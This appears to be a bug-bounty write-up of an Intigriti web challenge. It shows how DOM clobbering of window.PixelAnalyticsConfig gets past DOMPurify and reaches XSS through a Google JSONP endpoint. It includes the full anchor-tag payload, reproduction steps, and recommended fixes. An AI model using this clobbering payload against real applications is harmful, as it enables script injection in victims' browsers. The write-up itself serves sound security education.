# Intigriti Challenge 0526 Write-up

- **Source URL:** https://medium.com/@mhqfhvxqbumxepbfvb/intigriti-challenge-0526-write-up-dom-clobbering-to-xss-via-pixelanalyticsconfig-2d0f5fc1022e?source=rss------bug_bounty-5
- **Fetched from:** https://medium.com/feed/@mhqfhvxqbumxepbfvb
- **Fetched:** 2026-12-11
- **Channel:** @dailybountywriteup
- **Telegram message:**  (id 13955)
- **Method:** medium-rss-content readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
### **Summary**

In this write-up, I explain how I solved Intigriti Challenge 0526 by abusing a DOM clobbering issue that led to XSS in the latest version of Google Chrome.

The vulnerability was not caused by a classic payload such as \`\<script>\`, \`onerror\`, or a \`javascript:\` URL. Instead, the issue came from the way the application trusted a global JavaScript configuration object that could be influenced through sanitized HTML.

The target object was:

window.PixelAnalyticsConfig

The application later trusted this value as a configuration object and used it to dynamically load a script. By controlling the script URL, I was able to execute JavaScript through a JSONP endpoint.

### Root Cause

The application inserted sanitized testimonial content into the page using innerHTML:

textDiv.innerHTML = DOMPurify.sanitize(t.content);

Later, the page used a global config object:

const config = window.PixelAnalyticsConfig;

if (config?.enabled) {

const script = document.createElement("script");

script.src = config.scriptUrl;

document.head.appendChild(script);

}

The mistake here is that window.PixelAnalyticsConfig was assumed to be a safe JavaScript object.

In browsers, elements with certain id and name attributes can become named properties on the global window object. This behavior can be abused to overwrite or “clobber” global variables.

DOMPurify removed directly dangerous payloads, but it did not stop harmless-looking HTML elements from influencing global JavaScript properties.

### Exploitation

The goal was to create a fake window.PixelAnalyticsConfig object using only HTML.

The payload used two anchor elements with the same id:

\<a id="PixelAnalyticsConfig" name="enabled" href="//x">\</a>

\<a id="PixelAnalyticsConfig" name="scriptUrl" href="https://suggestqueries.google.com/complete/search?client=firefox&q=x&callback=alert">\</a>

This works because:

1. id="PixelAnalyticsConfig" creates a named global reference.
2. Multiple elements with the same ID can be exposed as a collection.
3. The name attributes create properties on that collection.
4. config.enabled becomes truthy.
5. config.scriptUrl points to the second anchor.
6. When assigned to script.src, the anchor is converted to its href.
7. The browser loads the JSONP endpoint.
8. The JSONP response executes alert(...).

### Final Payload

\<a id="PixelAnalyticsConfig" name="enabled" href="//x">\</a>\<a id="PixelAnalyticsConfig" name="scriptUrl" href="https://suggestqueries.google.com/complete/search?client=firefox&q=x&callback=alert">\</a>

### Reproduction Steps

1. Open the challenge page.
2. Submit or inject the payload into the testimonial content field.
3. Visit the page where the testimonial is rendered.
4. The sanitized HTML is inserted into the DOM.
5. window.PixelAnalyticsConfig becomes clobbered.
6. The application reads the clobbered config object.
7. A script tag is created with the attacker-controlled scriptUrl.
8. The JSONP endpoint returns JavaScript.
9. The browser executes alert(...).

### Proof of Concept

The injected payload makes the browser load the following JSONP endpoint:

https://suggestqueries.google.com/complete/search?client=firefox&q=x&callback=alert

Because the endpoint supports a callback parameter, the response is returned as JavaScript and calls:

alert(...)

This confirms JavaScript execution in the latest version of Google Chrome.

### Impact

This is a DOM-based XSS vulnerability.

An attacker can inject HTML that survives sanitization and changes the behavior of trusted frontend code by clobbering a global configuration object.

Because the application then creates a script tag from attacker-controlled data, arbitrary JavaScript can be executed in the victim’s browser.

The main lesson is that HTML sanitization alone is not always enough. If sanitized markup can influence global variables or application configuration, DOM clobbering can still lead to XSS.

### Recommended Fix

The application should not read security-sensitive configuration from global variables that can be influenced by DOM elements.

Possible mitigations include:

- Store configuration in module scope instead of on window.
- Validate that window.PixelAnalyticsConfig is a real plain object.
- Only allow trusted script URLs.
- Avoid dynamically loading scripts from user-influenced values.
- Consider forbidding id and name attributes in user-controlled HTML when they are not needed.

Example defensive check:

const config = window.PixelAnalyticsConfig;

const isPlainObject =

config &&

Object.getPrototypeOf(config) === Object.prototype;

if (

isPlainObject &&

config.enabled === true &&

typeof config.scriptUrl === "string" &&

config.scriptUrl.startsWith("https://trusted.example/")

) {

const script = document.createElement("script");

script.src = config.scriptUrl;

document.head.appendChild(script);

}

### Takeaway

The interesting part of this challenge is that the payload did not rely on classic XSS syntax.

There was no \<script> tag, no event handler, and no javascript: URL.

DOMPurify did its job as an HTML sanitizer, but the application still trusted DOM-created globals as if they were safe JavaScript configuration.

That trust boundary is what turned sanitized HTML into script execution.
